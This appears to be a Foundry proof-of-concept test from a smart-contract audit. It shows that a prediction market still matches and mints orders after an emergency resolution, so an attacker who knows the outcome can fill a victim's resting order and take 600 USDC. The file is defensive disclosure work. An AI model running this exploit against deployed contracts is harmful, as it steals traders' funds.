// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {SystemDeploy} from "./invariants/Base.sol";
import {IMarketController} from "../../src/Market/IMarketController.sol";

/// FZ-H2 (INV-07 break): after emergencyResolveMarket resolves the current epoch of a resolutionTime==0 market,
/// executeOrderMatch still JIT-mints on that resolved condition. A trader who knows the result takes the
/// winning side of a resting order and claims 1:1 immediately; the resting order's signer loses its stake.
contract FZ_H2 is SystemDeploy {
    bytes32 constant Q = keccak256("FZ_H2");
    uint256 constant PK_A = 0xA11CE; // victim with resting buy-YES order
    uint256 constant PK_B = 0xB0B; // attacker
    uint256 constant PK_M = 0xDEAD;
    address alice;
    address bob;
    address matcherEOA;

    function setUp() public {
        _deploySystem();
        alice = vm.addr(PK_A);
        bob = vm.addr(PK_B);
        matcherEOA = vm.addr(PK_M);
        vm.prank(owner);
        controller.setAuthorizedMatcher(matcherEOA, true);
        vm.startPrank(matcherEOA);
        controller.setTreasury(treasury);
        controller.createMarket(Q, 2, 0, 0); // continuous market: resolutionTime 0, manual epochs
        vm.stopPrank();
        _fund(alice, 1_000e6);
        _fund(bob, 1_000e6);
    }

    function _fund(address u, uint256 amt) internal {
        usdc.mint(u, amt);
        vm.startPrank(u);
        usdc.approve(address(vault), amt);
        vault.depositCollateral(amt);
        vm.stopPrank();
    }

    function test_FZ_H2_tradeAndClaimOnResolvedCondition() public {
        // Alice rests a buy order for YES (outcome 1) at $0.60, valid for a day.
        IMarketController.Order memory buy =
            IMarketController.Order(alice, Q, 1, 1_000e6, 6000, 1, block.timestamp + 1 days, true);
        bytes memory bs = _sign(PK_A, buy);

        // Current epoch is resolved: NO (outcome 2) wins.
        vm.prank(matcherEOA);
        controller.emergencyResolveMarket(Q, 2, _root(2));
        bytes32 cid = market.getConditionId(oracle, Q, 2, 0);
        assertTrue(resolver.getResolutionStatus(cid));
        assertTrue(market.isMarketOpen(Q), "market still open");

        // Bob signs a crossing sell-YES order; the matcher fills it against Alice's valid resting order.
        IMarketController.Order memory sell =
            IMarketController.Order(bob, Q, 1, 1_000e6, 6000, 2, block.timestamp + 1 days, false);
        bytes memory ss = _sign(PK_B, sell);
        vm.prank(matcherEOA);
        controller.executeOrderMatch(buy, sell, bs, ss, 1_000e6); // succeeds on a resolved condition

        // Bob holds the known-winning NO tokens and claims immediately.
        vm.prank(bob);
        controller.claimWinnings(Q, 1, 2, new bytes32[](0));

        assertEq(vault.getAvailableBalance(bob), 1_600e6, "attacker +600 USDC");
        assertEq(vault.getAvailableBalance(alice), 400e6, "victim lost 600 USDC to a known-losing token");
        uint256 yes = positionTokens.getTokenId(cid, 1);
        assertEq(positionTokens.balanceOf(alice, yes), 1_000e6, "victim holds worthless resolved-loser tokens");
    }
}
